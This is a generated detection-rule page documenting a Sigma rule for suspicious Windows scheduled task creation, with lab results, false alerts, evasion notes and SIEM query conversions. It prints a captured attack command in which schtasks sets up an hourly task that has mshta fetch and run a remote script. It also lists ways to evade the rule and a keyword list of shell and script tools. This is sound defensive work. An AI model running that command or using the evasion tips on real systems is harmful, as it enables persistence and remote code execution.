<!-- Made by `ruleproof convert` from rules/, cases/, queries/ and results/. Do not edit by hand. -->
[RuleProof](../../README.md) / [All 16 rules](README.md)

# Suspicious scheduled task

A scheduled task starts a program at a set time or when someone logs in. Attackers use one to come back after a restart, or to download their code again every hour.

| ATT&CK | Severity | First lab | Second lab | Alerts on normal machines |
|---|---|---|---|---|
| [T1053.005](https://attack.mitre.org/techniques/T1053/005/) Scheduled Task | Medium | 5 recordings | 3 of 4 | 6 on seven machines |

> [!NOTE]
> Written in round two, after the locked test. All seven normal machines were used to tune it, so its alert count is not a test on new machines.

## The alert

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="../images/rules/scheduled-task-creation-dark.png">
  <img width="600" src="../images/rules/scheduled-task-creation-light.png" alt="Windows event 1 from IEWIN7, with the parts that give the attack away marked in yellow. The same record is below as text.">
</picture>

The command line of schtasks /create shows everything: /tr is the program, /sc is the schedule and /ru is the account.

Every 60 minutes this task downloads a script and runs it. The name MSOFFICE\_ is meant to look like Microsoft Office.

<details>
<summary>The same record as text</summary>

```
Channel      Microsoft-Windows-Sysmon/Operational
EventID      1
Computer     IEWIN7
RecordID     4129
Time         2019-05-21T15:32:59.7698258Z
Image        C:\Windows\System32\schtasks.exe
CommandLine  "C:\Windows\System32\schtasks.exe" /Create /sc MINUTE /MO 60 /TN MSOFFICE_ /TR "mshta.exe https://hotelesms.com/Injection.txt" /F
ParentImage  C:\Windows\System32\mshta.exe
User         IEWIN7\IEUser
```

From `exec_persist_rundll32_mshta_scheduledtask_sysmon_1_3_11.evtx`.

</details>

## What to do first

1. Read the action after /tr. For /xml, export the task with schtasks /query /tn NAME /xml.
2. Look at the parent. An installer from a known vendor is probably harmless. mshta.exe or Word is not.
3. Check the account. /ru System from a normal user session is a warning sign.
4. See if the task already ran, and what it started.
5. If it downloads or decodes something, block the address and escalate.

## How an attacker avoids it

- Create the task with PowerShell or directly in the registry, without schtasks.exe.
- Start an ordinary looking program from a normal folder.
- Change an existing task instead of creating one. The second lab does this, and the rule misses it.

## The rule

```yaml
logsource:
    product: windows
    category: process_creation
detection:
    create:
        Image|endswith: '\schtasks.exe'
        CommandLine|contains: '/create'
    suspicious_action:
        CommandLine|contains:
            - 'mshta'
            - 'powershell'
            - 'cmd.exe'
            - 'cmd /c'
            - 'wscript'
            - 'cscript'
            - 'rundll32'
            - 'regsvr32'
            - 'http:'
            - 'https:'
            - 'GLOBALROOT'
            - ':\Users\Public\'
            - ':\Windows\Temp\'
    definition_from_temp:
        CommandLine|contains|all:
            - '/xml'
            - '\AppData\Local\Temp\'
    condition: create and (suspicious_action or definition_from_temp)
```

[Open the full rule](../../rules/next/scheduled-task-creation.yml)

The first draft alerted on every new task, and most installers create one. The final rule wants a suspicious action: a script tool or shell, a web address, a shadow copy, or a task file in a temporary folder.

Six false alerts remain, all from installers. Excluding their temporary folder by name would bring that down to one, but an attacker can name a folder the same way. A few alerts on installation day are the lower price.

<details>
<summary>The first draft</summary>

```yaml
logsource:
    product: windows
    category: process_creation
detection:
    selection:
        Image|endswith: '\schtasks.exe'
        CommandLine|contains: '/create'
    condition: selection
```

</details>

## Results

| Normal machine | Used for | Events checked | Alerts |
|---|---|---:|---:|
| Windows 10 | tuning | 2,215 | 1 |
| Server 2022, domain controller | tuning | 3,759 | 0 |
| Server 2022 | tuning | 1,274 | 0 |
| Windows 7 | tuning | 659 | 0 |
| Windows 11 | tuning | 2,246 | 0 |
| Windows 11, from 2023 | tuning | 2,323 | 5 |
| Server 2022 on Azure | tuning | 2,617 | 0 |

All six alerts are installers that unpack a task file to a temporary folder: Avira and one other.

<details>
<summary>What caused the 6 alerts</summary>

| Program or user | Alerts |
|---|---:|
| `avira_spotlight_setup_laun.tmp` | 4 |
| `target.tmp` | 1 |
| `avira_____laun-finalmigration-alpha.exe` | 1 |

</details>

**Found in the first lab**

- `rundll32_cmd_schtask.evtx`, record 424079
- `PanacheSysmon_vs_AtomicRedTeam01.evtx`, records 4086, 4090
- `exec_persist_rundll32_mshta_scheduledtask_sysmon_1_3_11.evtx`, record 4129
- `sysmon_exec_from_vss_persistence.evtx`, record 6195
- `sysmon_1_11_exec_as_system_via_schedtask.evtx`, record 16243

**Found in the second lab**

- Remote Scheduled Task Creation
- Empire Elevated Scheduled Tasks
- Empire Userland Scheduled Tasks

**Not found, and why**

- Remote Scheduled Task Modification: It changes an existing task with /change, and the rule only looks for /create.
- `panache_sysmon_vs_EDRTestingScript.evtx`: Record 5002: The task starts calc.exe from System32. Nothing in the action is suspicious, only the test itself is.

## In your SIEM

<details>
<summary>Elasticsearch, tested on 339,711 events</summary>

```lucene
winlog.channel:Microsoft\-Windows\-Sysmon\/Operational AND (event.code:1 AND ((process.executable:*\\schtasks.exe AND process.command_line:*\/create*) AND ((process.command_line:(*mshta* OR *powershell* OR *cmd.exe* OR *cmd\ \/c* OR *wscript* OR *cscript* OR *rundll32* OR *regsvr32* OR *http\:* OR *https\:* OR *GLOBALROOT* OR *\:\\Users\\Public\\* OR *\:\\Windows\\Temp\\*)) OR (process.command_line:*\/xml* AND process.command_line:*\\AppData\\Local\\Temp\\*))))
```

</details>

<details>
<summary>Splunk, converted but not run</summary>

```spl
source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 Image="*\\schtasks.exe" CommandLine="*/create*" (CommandLine IN ("*mshta*", "*powershell*", "*cmd.exe*", "*cmd /c*", "*wscript*", "*cscript*", "*rundll32*", "*regsvr32*", "*http:*", "*https:*", "*GLOBALROOT*", "*:\\Users\\Public\\*", "*:\\Windows\\Temp\\*") OR (CommandLine="*/xml*" CommandLine="*\\AppData\\Local\\Temp\\*"))
```

</details>

<details>
<summary>Microsoft Defender XDR, converted but not run</summary>

```kusto
DeviceProcessEvents
| where (FolderPath endswith "\\schtasks.exe" and ProcessCommandLine contains "/create") and ((ProcessCommandLine contains "mshta" or ProcessCommandLine contains "powershell" or ProcessCommandLine contains "cmd.exe" or ProcessCommandLine contains "cmd /c" or ProcessCommandLine contains "wscript" or ProcessCommandLine contains "cscript" or ProcessCommandLine contains "rundll32" or ProcessCommandLine contains "regsvr32" or ProcessCommandLine contains "http:" or ProcessCommandLine contains "https:" or ProcessCommandLine contains "GLOBALROOT" or ProcessCommandLine contains ":\\Users\\Public\\" or ProcessCommandLine contains ":\\Windows\\Temp\\") or (ProcessCommandLine contains "/xml" and ProcessCommandLine contains "\\AppData\\Local\\Temp\\"))
```

</details>

---

Previous: [LSASS memory access, version 2](lsass-memory-access-v2.md). Next: [PsExec, even when renamed](psexec-named-pipe.md).
